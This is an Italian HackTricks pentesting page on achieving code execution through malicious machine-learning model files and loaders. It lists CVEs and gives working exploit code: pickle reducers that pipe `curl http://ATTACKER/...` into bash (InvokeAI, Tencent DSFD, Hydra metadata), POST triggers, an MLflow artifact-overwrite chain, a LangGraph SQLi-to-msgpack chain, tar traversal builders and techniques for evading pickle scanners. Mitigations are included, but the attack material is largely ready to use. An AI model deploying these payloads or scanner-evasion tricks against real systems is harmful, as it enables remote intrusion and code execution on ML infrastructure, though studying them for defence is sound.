# <span class="translation-source-anchor" id="models-rce"></span>Modelli RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Caricamento di modelli con RCE

I modelli di machine learning vengono generalmente condivisi in diversi formati, come ONNX, TensorFlow, PyTorch, ecc. Questi modelli possono essere caricati sui computer degli sviluppatori o nei sistemi di produzione per essere utilizzati. Di solito i modelli non dovrebbero contenere codice dannoso, ma in alcuni casi possono essere usati per eseguire codice arbitrario sul sistema, come funzionalità prevista o a causa di una vulnerabilità nella libreria di caricamento dei modelli.

La tabella seguente elenca alcune vulnerabilità rappresentative di questa categoria:

| **Framework / strumento**        | **Vulnerabilità (CVE, se disponibile)**                                                    | **Vettore RCE**                                                                                                                           | **Riferimenti**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Deserializzazione non sicura in* `torch.load` **(CVE-2025-32434)**                                                              | Un pickle dannoso nel checkpoint del modello provoca l'esecuzione di codice (aggirando la protezione `weights_only`)                                        | |
| **TorchServe** di PyTorch      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF e download di un modello dannoso provocano l'esecuzione di codice; RCE tramite deserializzazione Java nell'API di gestione                                        | |
| **Trasformatori4Rec di NVIDIA Merlin** | Deserializzazione non sicura del checkpoint tramite `torch.load` **(CVE-2025-23298)**                                           | Un checkpoint non attendibile attiva un reducer pickle durante `load_model_trainer_states_from_checkpoint` → esecuzione di codice nel worker ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (checkpointer SQLite/Redis) | SQLi e hook di estensione MessagePack non sicuro **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | La chiave `filter` controllata dall'utente inserisce sintassi SQL/percorso JSON, `UNION SELECT` crea una riga di checkpoint falsa, quindi la deserializzazione `msgpack` importa e chiama codice Python scelto dall'aggressore | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML non sicuro) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Il caricamento di un modello da YAML usa `yaml.unsafe_load` (esecuzione di codice) <br> Il caricamento di un modello con il livello **Lambda** esegue codice Python arbitrario          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (analisi di TFLite)                                                                                          | Un modello `.tflite` creato ad arte provoca un overflow di interi → corruzione dell’heap (potenziale RCE)                                                      | |
| **Scikit-learn** (in Python)   | **CVE-2020-13092** (joblib/serializzazione pickle)                                                                                           | Il caricamento di un modello tramite `joblib.load` esegue il pickle contenente il payload `__reduce__` dell’aggressore                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` non sicuro) *contestato*                                                                              | L’impostazione predefinita di `numpy.load` consentiva array di oggetti serializzati con pickle: un file `.npy/.npz` malevolo provoca l’esecuzione di codice                                            | |
| **ONNX / ambiente di esecuzione ONNX**     | **CVE-2022-25882** (attraversamento delle directory) <br> **CVE-2024-5187** (attraversamento di archivi tar)                                                    | Il percorso dei pesi esterni di un modello ONNX può uscire dalla directory (lettura di file arbitrari) <br> Un archivio tar contenente un modello ONNX malevolo può sovrascrivere file arbitrari (causando RCE) | |
| ONNX Runtime (rischio di progettazione)  | *(Nessun CVE)* Operazioni personalizzate / flusso di controllo ONNX                                                                                    | Un modello con un operatore personalizzato richiede il caricamento di codice nativo dell’aggressore; grafi di modelli complessi possono abusare della logica per eseguire calcoli imprevisti   | |
| **Server NVIDIA Triton**    | **CVE-2023-31036** (attraversamento dei percorsi)                                                                                          | L’uso dell’API di caricamento dei modelli con `--model-control` abilitato consente l’attraversamento relativo dei percorsi per scrivere file (ad es., sovrascrivere `.bashrc` per ottenere RCE)    | |
| **GGML (formato GGUF)**      | **CVE-2024-25664 … 25668** (overflow multipli dell’heap)                                                                         | Un file di modello GGUF malformato causa overflow del buffer nell’heap durante l’analisi, consentendo l’esecuzione di codice arbitrario sul sistema della vittima                     | |
| **Keras (formati precedenti)**   | *(Nessuna nuova CVE)* Modello Keras H5 legacy                                                                                         | Un modello HDF5 (`.h5`) malevolo con codice in un livello Lambda viene comunque eseguito al caricamento (la modalità safe_mode di Keras non copre il formato precedente: «attacco di downgrade») | |
| **Altri** (generale)        | *Difetto di progettazione* – Serializzazione Pickle                                                                                         | Molti strumenti ML (ad es. i formati di modello basati su pickle e `pickle.load` di Python) eseguono codice arbitrario incorporato nei file del modello, a meno che non vengano adottate misure di mitigazione | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Metadati non attendibili passati a `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | I metadati/la configurazione del modello controllati dall'autore dell'attacco impostano `_target_` su un callable arbitrario (ad es. `builtins.exec`) → eseguito durante il caricamento, anche con formati «sicuri» (`.safetensors`, `.nemo`, `config.json` del repository) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Inoltre, esistono modelli basati su pickle in Python, come quelli usati da [PyTorch](https://github.com/pytorch/pytorch/security), che possono essere utilizzati per eseguire codice arbitrario nel sistema se non vengono caricati con `weights_only=True`. Pertanto, qualsiasi modello basato su pickle potrebbe essere particolarmente vulnerabile a questo tipo di attacchi, anche se non è elencato nella tabella qui sopra.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Elusione dei controlli statici sui checkpoint basati su pickle

Un percorso di caricamento del modello che chiama `pickle.load()`, `joblib.load()` o `torch.load(..., weights_only=False)` senza restrizioni è un punto di esecuzione, non un semplice parser.<sup>[[22]](#references)</sup> In PyTorch 2.6, `torch.load()` usa `weights_only=True` come valore predefinito quando non viene fornito un modulo pickle personalizzato; gli esempi qui sotto richiedono un loader senza restrizioni o un'applicazione che disabiliti questa protezione per caricare un oggetto non supportato.<sup>[[4]](#references)</sup> Un esito positivo dell'analisi statica non modifica questo limite.<sup>[[21]](#references)</sup>

Vedi [Deserializzazione di pickle in Python](../pentesting-web/deserialization/#pickle) per il primitivo di base `__reduce__` e [la allowlist di importazione ML di Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) per i controlli di importazione in fase di esecuzione.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Registra un callable, quindi risolvilo con `EXT2`

Un pickle può invocare `copyreg.add_extension` tramite `REDUCE`, registrando una coppia modulo/nome con un codice di estensione numerico scelto dall'autore dell'attacco. Una successiva istruzione `EXT2` risolve quel codice nel callable, che può essere invocato da un'altra `REDUCE`. Il callable critico, quindi, non è l'operando di un opcode `GLOBAL` o `STACK_GLOBAL`. Binarly lo ha dimostrato con `multiprocessing.util.spawnv_passfds`; quattro dei cinque scanner valutati non lo hanno rilevato, mentre SaferPickle lo ha individuato. La modifica del registro e la risoluzione di `EXT2` avvengono nella stessa operazione di unpickling.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Questo è uno schema di opcode, non un checkpoint completo: il loader esterno deve accettare il flusso pickle circostante. Uno scanner che cerca callable pericolose solo negli operandi `GLOBAL` non rileva la ricerca successiva; uno scanner senza supporto per `EXT2` potrebbe non riuscire a produrre un verdetto. Una allowlist rigorosa potrebbe comunque rifiutare `copyreg.add_extension` in sé.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Nascondere tipi di oggetti codice costruiti dietro funzioni ordinarie

Un'altra catena pickle può ottenere `FunctionType` da `type(copy.copy)` e `CodeType` da `type(copy.copy.__code__)`, quindi costruire un oggetto codice a partire da bytecode fornito, racchiuderlo in una funzione e chiamarlo. La variante pubblicata ottiene `__code__` tramite `operator.methodcaller('__getattribute__', '__code__')`, quindi il pickle non deve importare nessuno dei due costruttori per nome. La disposizione dei campi di `CodeType(...)` e il bytecode dipendono dalla versione di CPython; un payload creato per un interprete diverso può non riuscire prima dell'esecuzione. SaferPickle ha comunque segnalato il campione dimostrativo, ma lo ha declassato a `suspicious`; gli altri quattro scanner valutati non lo hanno rilevato.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Attivare un secondo caricamento del modello tramite un argomento pickle

Un pickle esterno può chiamare `torch.storage._load_from_bytes` passando come argomento un modello serializzato fornito dall'autore dell'attacco. Questa funzione chiama `torch.load(io.BytesIO(b), weights_only=False)`, quindi il modello annidato viene deserializzato senza la restrizione weights-only, anche se a uno scanner di opcode di primo livello appare come byte passati a una singola funzione chiamabile. Il caricamento esterno deve comunque consentire quella funzione chiamabile; `weights_only=True` non fa sì automaticamente che il pickle esterno la accetti. Gli scanner che non esaminano ricorsivamente i byte annidati possono non rilevare la catena interna `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Risolvere un nome di modulo pickle legacy al momento del caricamento

Per i protocolli pickle inferiori a 3, l'impostazione predefinita di Python `fix_imports=True` associa un riferimento `GLOBAL` a `commands.run` con `subprocess.run` tramite `_compat_pickle.IMPORT_MAPPING`. Uno scanner che confronta la stringa letterale del modulo con una denylist di `subprocess` può quindi non rilevare la funzione chiamabile in fase di esecuzione. Ciò richiede un caricatore che mantenga la mappatura di compatibilità e accetti gli argomenti della chiamata risultante.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Instradare un checkpoint non ZIP oltre uno scanner che accetta solo ZIP

La selezione del formato può fallire indipendentemente dall'ispezione degli opcode: Binarly ha rilevato che ModelScan 0.8.8 instradava i file `.bin`, `.pt`, `.pth` e `.ckpt` a uno scanner PyTorch specifico per ZIP e saltava un flusso pickle non ZIP invece di ripiegare sullo scanner per pickle semplice. Ha inoltre documentato un layout legacy di modello TAR accettato da `torch.load()`, ma non ispezionato da ModelScan e JFrog. Si tratta di lacune specifiche delle versioni degli scanner, non di caratteristiche di tutti gli scanner di modelli.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Eseguire codice prima che un parser statico raggiunga una coda malformata

Uno scanner che percorre integralmente un pickle con `pickletools.genops()` può generare un errore su un opcode troncato dopo un `REDUCE` valido. L'unpickler senza restrizioni ha già invocato la funzione chiamabile prima di incontrare quella coda, anche se il caricamento complessivo in seguito genera un'eccezione. Nel campione descritto, un `BINUNICODE` troncato era collocato subito dopo il `REDUCE` che eseguiva il codice, facendo fallire `pickletools.genops()` dopo che si era già verificato l'effetto collaterale della scrittura su file. Questo aggira uno scanner solo se considera pulito l’errore di parsing o ignora il file. È utile solo quando l’effetto collaterale è rilevante senza che venga restituito correttamente un modello; un sistema che richiede il completamento del caricamento potrebbe rifiutare l’artefatto.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Metadati Hydra → RCE (funziona anche con safetensors)

`hydra.utils.instantiate()` importa e chiama qualsiasi `_target_` puntato da un percorso con punti in un oggetto di configurazione/metadati. Quando librerie come Hugging Face Transformers passano **metadati di modello non attendibili** a `instantiate()`, un utente malintenzionato può fornire una funzione chiamabile e gli argomenti che ne causano l’esecuzione immediata durante il caricamento del modello (non è necessario pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Esempio di payload (funziona in `.nemo` di `model_config.yaml`, in `config.json` del repository o in `__metadata__` all’interno di `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Punti chiave:
- Attivato prima dell’inizializzazione del modello in NeMo `restore_from/from_pretrained`, nei coder Hugging Face di uni2TS e nei loader di FlexTok.
- La block-list di stringhe di Hydra può essere aggirata tramite percorsi di importazione alternativi (ad es. `enum.bltns.eval`) o nomi risolti dall’applicazione (ad es. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok analizza anche metadati convertiti in stringa con `ast.literal_eval`, consentendo un DoS (sovraccarico di CPU/memoria) prima della chiamata Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE in InvokeAI tramite `torch.load` (CVE-2024-12029)

`InvokeAI` è una popolare interfaccia web open source per Stable-Diffusion. Le versioni **5.3.1 – 5.4.2** espongono l’endpoint REST `/api/v2/models/install`, che consente agli utenti di scaricare e caricare modelli da URL arbitrari.<sup>[[1]](#references)</sup>

Internamente, l’endpoint finisce per chiamare:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Quando il file fornito è un **checkpoint PyTorch (`*.ckpt`)**, `torch.load` esegue una **deserializzazione pickle**.  Poiché il contenuto proviene direttamente dall’URL controllato dall’utente, un utente malintenzionato può inserire nel checkpoint un oggetto malevolo dotato di un metodo `__reduce__` personalizzato; il metodo viene eseguito **durante la deserializzazione**, causando **l’esecuzione di codice da remoto (RCE)** sul server InvokeAI.

Alla vulnerabilità è stato assegnato **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Procedura dettagliata di sfruttamento

1. Crea un checkpoint malevolo:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Ospita `payload.ckpt` su un server HTTP sotto il tuo controllo (ad es. `http://ATTACKER/payload.ckpt`).
3. Attiva l’endpoint vulnerabile (non è richiesta autenticazione):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Quando InvokeAI scarica il file, chiama `torch.load()` → il gadget `os.system` viene eseguito e l’utente malintenzionato ottiene l’esecuzione di codice nel contesto del processo InvokeAI.

Exploit già pronto: il modulo **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatizza l’intero flusso.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Condizioni

•  InvokeAI 5.3.1-5.4.2 (il flag di scansione predefinito è **false**)
•  `/api/v2/models/install` raggiungibile dall'aggressore
•  Il processo dispone delle autorizzazioni per eseguire comandi shell

#### <span class="translation-source-anchor" id="mitigations"></span>Mitigazioni

* Aggiorna a **InvokeAI ≥ 5.4.3** : la patch imposta `scan=True` come valore predefinito ed esegue la scansione antimalware prima della deserializzazione.<sup>[[2]](#references)</sup>
* Per i dizionari di stato dei tensori, usa l’API documentata `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Questo limita l’unpickling, ma non previene gli attacchi di tipo denial of service.<sup>[[4]](#references)</sup>
* Applica elenchi di autorizzazione e firme alle fonti dei modelli ed esegui il servizio con privilegi minimi.

> ⚠️ Ricorda che **qualsiasi** formato basato su pickle di Python (inclusi molti file `.pt`, `.pkl`, `.ckpt`, `.pth`) è intrinsecamente insicuro da deserializzare se proviene da fonti non attendibili.

---

Per le versioni precedenti di InvokeAI dietro un proxy inverso, aggiungi queste regole alla posizione proxy di installazione dei modelli esistente. Nginx si ferma alla prima regola corrispondente, quindi la lista di autorizzazioni CI deve precedere `deny all`; invertire l’ordine blocca anche i client CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE in NVIDIA Merlin Transformers4Rec tramite `torch.load` non sicuro (CVE-2025-23298)

Transformers4Rec di NVIDIA (parte di Merlin) esponeva un caricatore di checkpoint non sicuro, che chiamava direttamente `torch.load()` sui percorsi forniti dall'utente. Poiché `torch.load` si basa su `pickle` di Python, un checkpoint controllato dall'aggressore può eseguire codice arbitrario tramite un reducer durante la deserializzazione.<sup>[[5]](#references)</sup>

Percorso vulnerabile (prima della correzione): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Perché questo porta a RCE: in Python pickle, un oggetto può definire un reducer (`__reduce__`/`__setstate__`) che restituisce una funzione richiamabile e i relativi argomenti. La funzione richiamabile viene eseguita durante l'unpickling. Se un oggetto di questo tipo è presente in un checkpoint, viene eseguito prima che vengano utilizzati i pesi.

Esempio minimo di checkpoint malevolo:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Vettori di distribuzione e portata dell'impatto:
- Checkpoint/modelli compromessi diffusi tramite repository, bucket o registri di artefatti
- Pipeline automatizzate di ripristino/distribuzione che caricano automaticamente i checkpoint
- L'esecuzione avviene all'interno dei worker di training/inferenza, spesso con privilegi elevati (ad es. root nei container)

Correzione: il commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) ha sostituito la chiamata diretta a `torch.load()` con un deserializzatore con restrizioni e basato su un elenco di autorizzazione, implementato in `transformers4rec/utils/serialization.py`. Il nuovo caricatore convalida i tipi e i campi e impedisce l'invocazione di funzioni richiamabili arbitrarie durante il caricamento.<sup>[[7]](#references)</sup>

Indicazioni di sicurezza specifiche per i checkpoint PyTorch:
- Non eseguire l'unpickling di dati non attendibili. Se possibile, preferisci formati non eseguibili come [Safetensors](https://huggingface.co/docs/safetensors/index) o ONNX.
- Se devi usare la serializzazione PyTorch, assicurati di impostare `weights_only=True` (supportato nelle versioni più recenti di PyTorch) oppure usa un unpickler personalizzato basato su un elenco di autorizzazione, simile a quello della patch di Transformers4Rec.<sup>[[4]](#references)</sup>
- Verifica la provenienza e le firme dei modelli e isola la deserializzazione (seccomp/AppArmor; utente non root; filesystem con restrizioni e nessun accesso in uscita alla rete).
- Monitora la creazione di processi figli imprevisti da parte dei servizi ML al caricamento dei checkpoint; traccia l'uso di `torch.load()`/`pickle`.

Riferimenti a POC e versioni vulnerabili/corrette:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Caricatore vulnerabile prima della patch: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC del checkpoint malevolo: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Caricatore dopo la patch: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Esempio – creazione di un modello PyTorch malevolo

- Crea il modello:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Carica il modello:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserializzazione di Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

FaceDetection-DSFD di Tencent espone un endpoint `resnet` che deserializza dati controllati dall’utente. ZDI ha confermato che un utente malintenzionato remoto può indurre una vittima a caricare una pagina/un file malevolo, farle inviare a tale endpoint un blob serializzato appositamente creato e attivare la deserializzazione come `root`, portando alla compromissione totale.

La sequenza dell’exploit rispecchia i tipici abusi di pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Qualsiasi gadget raggiungibile durante la deserializzazione (costruttori, `__setstate__`, callback del framework e così via) può essere sfruttato allo stesso modo, indipendentemente dal fatto che il trasporto avvenga tramite HTTP, WebSocket o un file depositato in una directory monitorata.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi nel checkpointer di LangGraph → RCE tramite MessagePack

Questa catena di attacco è interessante perché l’autore dell’attacco **non deve caricare un file di modello malevolo**. L’applicazione espone invece un’**API di persistenza per agenti IA** (`get_state_history(..., filter=...)`) e l’input dell’utente raggiunge il generatore di query del checkpointer.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. SQLi strutturale nei filtri dei metadati

Un modello SQLite vulnerabile era simile a:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Il valore viene associato in seguito, ma `query_key` viene concatenato alla **stringa del percorso JSON**, quindi un `'` all’interno della chiave del dizionario esce da `'$.{query_key}'` e inietta SQL. La stessa lezione vale per **percorsi JSON, identificatori, operatori, `LIMIT` e campi TTL**: i segnaposto proteggono solo i valori, non la sintassi strutturale delle query.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` può colpire sink a valle, non solo sottrarre dati

La query restituisce `type` e i byte `checkpoint` serializzati, che in seguito vengono usati come:

```python
self.serde.loads_typed((type, checkpoint))
```

Ciò significa che una SQLi nella clausola `WHERE` può iniettare una **riga di risultato falsa**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Se il codice successivo analizza, deserializza, scrive o esegue una qualsiasi colonna selezionata, occorre associare tali colonne ai rispettivi sink. In questo caso, la riga falsa trasforma la SQLi in **deserializzazione controllata dall’autore dell’attacco**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Gli hook di estensione MessagePack non sicuri equivalgono a gadget di codice

Il percorso `msgpack` di LangGraph usava un hook di estensione personalizzato che spacchettava una tupla annidata ed eseguiva:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Quindi un oggetto di estensione MessagePack che codifica qualcosa di equivalente a `("os", "system", "id > /tmp/pwned")` importa `os`, risolve `system` ed esegue il comando. Quando esaminate i framework di IA, controllate i **reviver personalizzati per MessagePack/JSON/pickle** alla ricerca di importazioni dinamiche, reflection o dispatch arbitrario di funzioni richiamabili.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Schema pratico di audit per i framework di agenti

Esamina qualsiasi input controllato dall’utente che raggiunge:
- API di elencazione della cronologia dello stato, della memoria, della riproduzione o dei checkpoint
- builder di filtri strutturati che generano SQL o frammenti di query Redis
- deserializzatori personalizzati (`pickle`, `msgpack`, hook per oggetti `json`, costruttori YAML)
- percorsi di ripristino che si fidano delle righe restituite dal livello di persistenza

Questa specifica catena ha interessato le distribuzioni self-hosted di LangGraph che utilizzavano checkpoint **SQLite** o **Redis** quando utenti non attendibili potevano controllare `filter`. Le versioni corrette indicate nella divulgazione erano `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` e `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Sovrascrittura di artefatti MLflow PyFunc fino all’esecuzione di codice tramite pickle

Un MLflow PyFunc creato da un `PythonModel` può archiviare l’oggetto serializzato come `python_model.pkl`. I metadati del modello indicano `mlflow.pyfunc.model` come loader e l’implementazione di MLflow usa questo nome di file per il modello Python salvato. Di conseguenza, l’accesso in scrittura all’archivio degli artefatti può consentire l’esecuzione di codice in un’altra applicazione che in seguito carica il modello.<sup>[[17]](#references)[[18]](#references)</sup>

La catena utile è **autorizzazione alla scrittura degli artefatti → sostituire il pickle → fare in modo che un consumer di inferenza lo ricarichi**. Per un esperimento che usa una radice `mlflow-artifacts:/...` tramite proxy, individua i percorsi degli artefatti dell’esperimento, dell’esecuzione e del modello. Il server di tracking espone `GET` e `PUT` su `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Un reducer minimale può eseguire un comando non appena il consumer effettua l’unpickling dell’artefatto. Generare il payload con la versione Python dichiarata in `MLmodel` evita problemi di compatibilità.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Attiva l’operazione che **carica il modello esistente**, ad esempio una previsione, una valutazione o un deployment. Non riaddestrare prima, perché l’addestramento potrebbe sostituire l’artefatto malevolo con un modello nuovo. Un errore dell’applicazione non esclude lo sfruttamento: il reducer restituisce lo stato di uscita intero del comando invece di un modello utilizzabile. Inizia con un effetto collaterale osservabile, come una richiesta ICMP o un callback HTTP, quindi sostituiscilo con il payload finale.<sup>[[20]](#references)</sup>

Durante la valutazione, distingui il permesso di creare un’esecuzione dal permesso di sovrascrivere gli artefatti appartenenti a un’altra esecuzione. Esamina l’autenticazione e i permessi di aggiornamento per singola esecuzione, verifica eventuali modifiche inattese a `python_model.pkl` e considera la provenienza e l’integrità del modello parte del perimetro di esecuzione. Il codice attuale di MLflow supporta anche l’impostazione di `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` e raccomanda artefatti models-from-code invece di caricare dati cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Server di modelli esposti e infrastruttura ML

Caricare un modello malevolo non è l’unico modo per eseguire codice sull’infrastruttura ML. Le API di invio dei job, gli endpoint di convalida del codice e il pull di modelli dai registry di servizi di IA self-hosted possono consentire l’esecuzione di codice senza alcun file del modello. Vedi [Servizi di IA self-hosted esposti](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modelli per il path traversal

Come commentato in [**questo post del blog**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), la maggior parte dei formati dei modelli utilizzati dai diversi framework di IA si basa su archivi, solitamente `.zip`. Pertanto, potrebbe essere possibile sfruttare questi formati per eseguire attacchi di path traversal, che consentono di leggere file arbitrari dal sistema in cui viene caricato il modello.<sup>[[16]](#references)</sup>

Ad esempio, con il codice seguente puoi creare un modello che, al caricamento, crea un file nella directory `/tmp`:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Oppure, con il codice seguente puoi creare un modello che, al caricamento, crea un collegamento simbolico alla directory `/tmp`:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Approfondimento: deserializzazione di .keras e ricerca di gadget

Per una guida specifica agli interni di .keras, all’RCE tramite il livello Lambda, al problema dell’importazione arbitraria nelle versioni ≤ 3.8 e alla ricerca di gadget nella allowlist dopo la correzione, consulta:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Blog OffSec – «CVE-2024-12029 – Deserializzazione di dati non attendibili in InvokeAI»](https://www.offsec.com/blog/cve-2024-12029/)
